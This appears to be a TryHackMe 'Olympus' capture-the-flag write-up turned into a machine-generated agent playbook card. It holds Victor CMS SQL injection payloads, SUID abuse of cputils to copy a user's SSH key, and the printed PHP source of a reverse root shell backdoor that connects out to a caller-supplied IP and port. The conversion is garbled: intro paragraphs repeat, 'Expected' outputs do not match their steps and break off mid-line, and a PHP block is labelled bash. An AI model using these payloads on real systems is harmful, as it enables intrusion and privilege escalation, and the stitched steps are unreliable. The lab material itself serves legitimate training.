---
id: challenge-olympus-6b26b4
name: Olympus
description: Welcome to my another writeup! In this TryHackMe Olympus room, there are tons of stuff that's worth learning! Without further ado, let's dive in.
category: web
triggers: [olympus, sql_injection, tryhackme]
tools: [feroxbuster, dirb, netcat, python, file, john]
artifacts: [.txt, .so]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-bed1a036c68c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Olympus

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-bed1a036c68c.json` (`TECH-B4F003DE48F65D18`)
**Source validation:** `imported`

## When to use

- Olympus
- sql_injection
- TryHackMe

## Steps

### 1. HTTP Port:

In the index page of http://olympus.thm, we can see "The old version of the website is still accessible on this domain.". Maybe we could find a directory that contains the old version of the website?? Let's try to find that via feroxbuster to enumerate any hidden directory! Feroxbuster Result: As we can see, we see /~webmaster/ and /static/. The /~webmaster/ directory seems interesting. Looks like the old version of the website is using Victor CMS. Let's use searchsploit to find public exploits. Documented artifact: ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus] └─# searchsploit victor cms ---------------------------------------------------------------------------------- --------------------------------- Exploit Title | Path ---------------------------------------------------------------------------------- --------------------------------- Victor CMS 1.0 - 'add_user' Persistent Cross-Site Scripting | php/webapps/48511.txt Victor CMS 1.0 - 'cat_id' SQL Injection | php/webapps/48485.txt Victor CM

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus] └─# feroxbuster -u http://olympus.thm/ -w /usr/share/wordlists/dirb/common.txt -e -t 100 -o ferox [...] 403 GET 9l 28w 276c http://olympus.thm/.htaccess 403 GET 9l 28w 276c http://olympus.thm/.hta 200 GET 459l 923w 8825c http://olympus.thm/static/style.css 301 GET 9l 28w 315c http://olympus.thm/~webmaster => http://olympus.thm/~webmaster/ 200 GET 58l 155w 2209c http://olympus.thm/static/images/watermelon.svg 403 GET 9l 28w 276c http://olympus.thm/~webmaster/

### 2. HTTP Port: (command 2)

In the index page of http://olympus.thm, we can see "The old version of the website is still accessible on this domain.". Maybe we could find a directory that contains the old version of the website?? Let's try to find that via feroxbuster to enumerate any hidden directory! Feroxbuster Result: As we can see, we see /~webmaster/ and /static/. The /~webmaster/ directory seems interesting. Looks like the old version of the website is using Victor CMS. Let's use searchsploit to find public exploits. Documented artifact: Description: The GET parameter 'category.php?cat_id=' is vulnerable to SQL Injection Payload: UNION+SELECT+1,2,VERSION(),DATABASE(),5,6,7,8,9,10+-- http://localhost/category.php?cat_id=-1+UNION+SELECT+1,2,VERSION(),DATABASE(),5,6,7,8,9,10+-- By exploiting the SQL Injection vulnerability by using the mentioned payload, an attacker will be able to retrieve the database name and version of mysql running on the server.

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus] └─# feroxbuster -u http://olympus.thm/ -w /usr/share/wordlists/dirb/common.txt -e -t 100 -o ferox [...] 403 GET 9l 28w 276c http://olympus.thm/.htaccess 403 GET 9l 28w 276c http://olympus.thm/.hta 200 GET 459l 923w 8825c http://olympus.thm/static/style.css 301 GET 9l 28w 315c http://olympus.thm/~webmaster => http://olympus.thm/~webmaster/ 200 GET 58l 155w 2209c http://olympus.thm/static/images/watermelon.svg 403 GET 9l 28w 276c http://olympus.thm/~webmaster/

### 3. HTTP Port: (command 3)

In the index page of http://olympus.thm, we can see "The old version of the website is still accessible on this domain.". Maybe we could find a directory that contains the old version of the website?? Let's try to find that via feroxbuster to enumerate any hidden directory! Feroxbuster Result: As we can see, we see /~webmaster/ and /static/. The /~webmaster/ directory seems interesting. Looks like the old version of the website is using Victor CMS. Let's use searchsploit to find public exploits. Documented artifact: http://olympus.thm/~webmaster/category.php?cat_id=-NULL+UNION+SELECT+NULL,NULL,concat(schema_name),NULL,NULL,NULL,NULL,NULL,NULL,NULL+%20FROM%20information_schema.schemata--

**Expected:** ┌──(root💀nam)-[~/ctf/thm/ctf/Olympus] └─# feroxbuster -u http://olympus.thm/ -w /usr/share/wordlists/dirb/common.txt -e -t 100 -o ferox [...] 403 GET 9l 28w 276c http://olympus.thm/.htaccess 403 GET 9l 28w 276c http://olympus.thm/.hta 200 GET 459l 923w 8825c http://olympus.thm/static/style.css 301 GET 9l 28w 315c http://olympus.thm/~webmaster => http://olympus.thm/~webmaster/ 200 GET 58l 155w 2209c http://olympus.thm/static/images/watermelon.svg 403 GET 9l 28w 276c http://olympus.thm/~webmaster/

### 4. www-data to zeus:

By enumerating manually, we can found that the /usr/bin/cputils binary has a SUID sticky bit. cputils binary Hmm... Looks like it's copying file? Also, the binary is owned by zeus. We also found that user zeus has .ssh directory, but www-data couldn't access. Since the /usr/bin/cputils has a SUID sticky bit, we can copy zeus's SSH private key, then we can use his private key to SSH into zeus!! Let's do this! Copy zeus's private SSH key: Unfortunately, zeus's private SSH key has a passphrase. But

**Expected:** www-data@olympus:/$ find / -perm -4000 2>/dev/null [...] /usr/bin/cputils [...] ... www-data@olympus:/$ ls -lah /usr/bin/cputils -rwsr-xr-x 1 zeus zeus 18K Apr 18 09:27 /usr/bin/cputils www-data@olympus:/$ /usr/bin/cputils ____ ____ _ _ _ / ___| _ \ _ _| |_(_) |___ | | | |_) | | | | __| | / __| | |___| __/| |_| | |_| | \__ \ \____|_| \__,_|\__|_|_|___/ Enter the Name of Source File: /etc/passwd Enter the Name of Target File: /tmp/passwd File copied successfully. www-data@olympus:/$ ls -lah /tmp 

### 5. zeus to root:

By enumerating manually, we can find that in the webroot (/var/www/html) directory has a weird directory called 0aB44fdS3eDnLkpsz3deGv8TttR4sc, and it's accessible to user root and group zeus! Hmm... Weird. Let's see what the VIGQFQFMYOST.php doing. VIGQFQFMYOST.php: Snodew reverse root shell backdoor?? Let's use our browser to browse that PHP website. http://10.10.xxx.xxx/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php It requires a password. However, in the VIGQFQFMYOST.php, we can see it's pa

```bash
Password: ');

set_time_limit(0);

$host = htmlspecialchars("$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]", ENT_QUOTES, "UTF-8");
if(!isset($_GET["ip"]) || !isset($_GET["port"])) die("snodew reverse root shell backdoorUsage:Locally: nc -vlp [port]Remote: $host?ip=[destination of listener]&port=[listening port]");
$ip = $_GET["ip"]; $port = $_GET["port"];

$write_a = null;
$error_a = null;

$suid_bd = "/lib/defended/libc.so.99";
$shell = "uname -a; w; $suid_bd";

chdir("/"); umask(0);
$sock = fsockopen($ip, $port, $errno, $errstr, 30);
if(!$sock) die("couldn't open socket");

$fdspec = array(0 => array("pipe", "r"), 1 => array("pipe", "w"), 2 => array("pipe", "w"));
$proc = proc_open($shell, $fdspec, $pipes);

if(!is_resource($proc)) die();

for($x=0;$x
```

**Expected:** zeus@olympus:/var/www/html$ ls -lahR .: total 28K drwxr-xr-x 3 www-data www-data 4.0K May 1 09:01 . drwxr-xr-x 5 root root 4.0K Mar 22 16:52 .. drwxrwx--x 2 root zeus 4.0K Jul 15 20:55 0aB44fdS3eDnLkpsz3deGv8TttR4sc -rwxr-xr-x 1 root root 11K Apr 18 17:18 index.html.old -rwxr-xr-x 1 root root 57 Apr 18 17:20 index.php ./0aB44fdS3eDnLkpsz3deGv8TttR4sc: total 12K drwxrwx--x 2 root zeus 4.0K Jul 15 20:55 . drwxr-xr-x 3 www-data www-data 4.0K May 1 09:01 .. -rwxr-xr-x 1 root zeus 0 Apr 14 09:54 inde

### 6. zeus to root: (command 2)

By enumerating manually, we can find that in the webroot (/var/www/html) directory has a weird directory called 0aB44fdS3eDnLkpsz3deGv8TttR4sc, and it's accessible to user root and group zeus! Hmm... Weird. Let's see what the VIGQFQFMYOST.php doing. VIGQFQFMYOST.php: Snodew reverse root shell backdoor?? Let's use our browser to browse that PHP website. http://10.10.xxx.xxx/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php It requires a password. However, in the VIGQFQFMYOST.php, we can see it's pa Documented artifact: root@olympus:/# cat /root/root.flag ### Congrats !! ### ( . ) ) ( (| . ) )\/ ( ( ( * ( (( / ))\)) ( ) ) ( \ )\( | ))( ) (| >) ))/ | )/ \(( ) \ ( ( . -. V )/ )( ( \ / . \ . \)) )) )( ( | | ) . ( / )( ,')) \ / \( `. ) (\> ,'/__ )) __`. / ( \ | / ___ ( \/ ___ \ | ( ( \.) |/ / \__ __/ \ \| )) . \. |> \ | __ | / : | ~V+-I_I_I-+V~ | : (. ( \: T\ _ _ /T : ./ \ : T^T T-+-T T^T ;<

**Expected:** zeus@olympus:/var/www/html$ ls -lahR .: total 28K drwxr-xr-x 3 www-data www-data 4.0K May 1 09:01 . drwxr-xr-x 5 root root 4.0K Mar 22 16:52 .. drwxrwx--x 2 root zeus 4.0K Jul 15 20:55 0aB44fdS3eDnLkpsz3deGv8TttR4sc -rwxr-xr-x 1 root root 11K Apr 18 17:18 index.html.old -rwxr-xr-x 1 root root 57 Apr 18 17:20 index.php ./0aB44fdS3eDnLkpsz3deGv8TttR4sc: total 12K drwxrwx--x 2 root zeus 4.0K Jul 15 20:55 . drwxr-xr-x 3 www-data www-data 4.0K May 1 09:01 .. -rwxr-xr-x 1 root zeus 0 Apr 14 09:54 inde

### 7. zeus to root: (command 3)

By enumerating manually, we can find that in the webroot (/var/www/html) directory has a weird directory called 0aB44fdS3eDnLkpsz3deGv8TttR4sc, and it's accessible to user root and group zeus! Hmm... Weird. Let's see what the VIGQFQFMYOST.php doing. VIGQFQFMYOST.php: Snodew reverse root shell backdoor?? Let's use our browser to browse that PHP website. http://10.10.xxx.xxx/0aB44fdS3eDnLkpsz3deGv8TttR4sc/VIGQFQFMYOST.php It requires a password. However, in the VIGQFQFMYOST.php, we can see it's pa Documented artifact: root@olympus:/# grep -orE '<REDACTED_FLAG>' root/root.flag:<REDACTED_FLAG> home/zeus/user.flag:<REDACTED_FLAG> Redacted/path:<REDACTED_FLAG>

**Expected:** zeus@olympus:/var/www/html$ ls -lahR .: total 28K drwxr-xr-x 3 www-data www-data 4.0K May 1 09:01 . drwxr-xr-x 5 root root 4.0K Mar 22 16:52 .. drwxrwx--x 2 root zeus 4.0K Jul 15 20:55 0aB44fdS3eDnLkpsz3deGv8TttR4sc -rwxr-xr-x 1 root root 11K Apr 18 17:18 index.html.old -rwxr-xr-x 1 root root 57 Apr 18 17:20 index.php ./0aB44fdS3eDnLkpsz3deGv8TttR4sc: total 12K drwxrwx--x 2 root zeus 4.0K Jul 15 20:55 . drwxr-xr-x 3 www-data www-data 4.0K May 1 09:01 .. -rwxr-xr-x 1 root zeus 0 Apr 14 09:54 inde

## Placeholders to review

`HTTP_HOST`, `REQUEST_URI`, `ENT_QUOTES`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
